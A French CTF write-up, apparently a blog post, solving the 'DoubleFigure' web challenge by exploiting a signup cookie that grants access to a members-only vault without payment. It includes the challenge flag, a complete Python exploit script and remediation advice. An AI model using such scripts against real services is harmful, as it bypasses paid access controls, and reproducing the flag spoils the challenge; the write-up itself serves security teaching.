---
title: "Hack The Holidays CTF 2026 : DoubleFigure (Web, Broken Access Control)"
description: "Un coffre réservé aux membres, protégé par un simple cookie posé à l'inscription."
date: 2026-12-28 20:10:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, broken-access-control, authorization]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Contrôle d'accès défaillant |
| **Difficulté** | Easy (75 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{268790358b2cb0989a1576c8675a7e83}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Un coffre « membres » protégé par un simple cookie d'inscription gratuit

**Présentation.** DoubleFigure est une salle de sport en ligne : en s'inscrivant, on accède à un coffre réservé aux membres contenant des plans de cours et des avantages membres. Le mot « members-only » appelle une question simple : le contrôle d'accès au coffre est-il réellement vérifié côté serveur, ou se contente-t-il de faire confiance à un cookie posé à l'inscription ?

**Reconnaissance.** La page d'accueil propose un lien « Members » vers `/members/vault` et un lien « Join » vers `/signup/plan`. Le coffre est donc à `/members/vault`, derrière une barrière d'inscription.

![La structure du site](/assets/img/posts/hack-the-holidays-2026/doublefigure/fig1_recon.png){: .shadow .rounded-10 }

L'accès direct à `/members/vault` sans rien est redirigé/refusé, il y a donc bien un gate. Mais de quelle nature ? On regarde le flux d'inscription.

**La vulnérabilité : le cookie d'inscription suffit.** Le flux `/signup/plan` (choix d'un plan) pose immédiatement un cookie de session « membre », avant tout paiement réel et sans vérification d'un abonnement effectif. Et `/members/vault` fait confiance à ce simple cookie pour servir le contenu premium. Autrement dit, la barrière ne vérifie pas que vous avez payé ni que votre compte a un statut premium vérifié côté serveur : elle vérifie seulement que vous détenez un cookie posé gratuitement à l'inscription. Il suffit donc de parcourir `/signup/plan` (ce qui pose le cookie frais de membre), puis de demander directement `/members/vault` avec ce cookie. C'est un contrôle d'accès défaillant (CWE-284) : l'accès à une ressource « payante/réservée » est accordé sur la base d'un jeton obtenu sans contrepartie.

**Capture du flag.** Avec le cookie frais d'inscription, `/members/vault` répond 200 et affiche la zone membres, dont le code d'avantages premium :

![Coffre membres -> flag](/assets/img/posts/hack-the-holidays-2026/doublefigure/fig2_flag.png){: .shadow .rounded-10 }

```
Active plan: premium. Your member perks code:
WEBVERSE{268790358b2cb0989a1576c8675a7e83}
```

**Flag :** `WEBVERSE{268790358b2cb0989a1576c8675a7e83}`

### Exploit final (script A vers Z)

`exploit.py` parcourt `/signup/plan` pour obtenir le cookie de membre, puis demande directement `/members/vault` et extrait le code d'avantages premium (le flag).

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "DoubleFigure" (Hack The Holiday's 2026, EASY, 75 pts)
------------------------------------------------------------------------------
Salle de sport. Le "coffre" reserve aux membres est sur /members/vault. Le flux
d'inscription (/signup/plan) pose IMMEDIATEMENT un cookie de session "membre"
-- sans paiement reel ni verification -- et /members/vault FAIT CONFIANCE a ce
cookie. Il suffit donc de s'inscrire (cookie frais) puis de demander le coffre
directement pour obtenir le code "member perks" premium = le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def main():
    # 1) parcourir le flux d'inscription pour obtenir un cookie de membre "frais"
    S.get(BASE + "/signup/plan", timeout=20)
    # on choisit un plan (le serveur pose le cookie membre sans paiement reel)
    for data in ({"plan": "premium"}, {"plan": "basic"}, {}):
        S.post(BASE + "/signup/plan", data=data, allow_redirects=True, timeout=20)
        # 2) demander le coffre directement avec ce cookie frais
        r = S.get(BASE + "/members/vault", timeout=20)
        m = re.search(r"WEBVERSE\{[^}]+\}", r.text)
        print(f"[*] signup {data} -> /members/vault {r.status_code} {'FLAG!' if m else ''}")
        if m:
            print("\n[+] FLAG :", m.group(0)); return
    # fallback : acces direct
    r = S.get(BASE + "/members/vault", timeout=20)
    m = re.search(r"WEBVERSE\{[^}]+\}", r.text)
    print("\n[+] FLAG :", m.group(0) if m else "(voir /members/vault)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le coffre réservé aux membres est sur `/members/vault`, apparemment protégé. Mais le flux d'inscription `/signup/plan` pose immédiatement un cookie de session « membre » sans paiement réel, et le coffre se contente de faire confiance à ce cookie. On s'inscrit donc (cookie frais), puis on demande directement `/members/vault` : le serveur nous sert le contenu premium, dont le code d'avantages membres qui est le flag.

**La logique derrière le challenge.** Il s'agit d'un contrôle d'accès défaillant (CWE-284 / OWASP A01). L'erreur de conception est de confondre « être inscrit » et « avoir droit au contenu premium » : le serveur accorde l'accès sur la simple présence d'un cookie obtenu gratuitement, sans vérifier un statut d'abonnement réellement validé (paiement, rôle premium côté serveur). C'est le même type de faille que les paywalls contournables : la ressource sensible est servie tant qu'un jeton « plausible » est présent, sans autorisation effective. Le challenge, « easy », illustre la base de l'audit d'accès : toujours tester l'accès direct aux ressources « réservées » et comprendre ce que le serveur vérifie vraiment.

**Comment corriger les failles.** L'accès à `/members/vault` doit être conditionné à une autorisation vérifiée côté serveur : l'utilisateur doit avoir un abonnement actif et payé, contrôlé à chaque requête (statut en base, rôle `premium`), et non la simple détention d'un cookie posé à l'inscription. Le cookie de session doit être signé/opaque et ne porter aucun « droit » auto-déclaré ; les droits se décident côté serveur. Enfin, le contenu premium (ici le code d'avantages) ne doit être rendu qu'après cette vérification d'autorisation, et idéalement les secrets ne devraient pas être de simples chaînes statiques servies dès que le gate cède. En résumé : séparer authentification (qui es-tu) et autorisation (as-tu le droit), et vérifier la seconde à chaque accès.

---

*Challenge résolu par **0xR3v3ng3r***
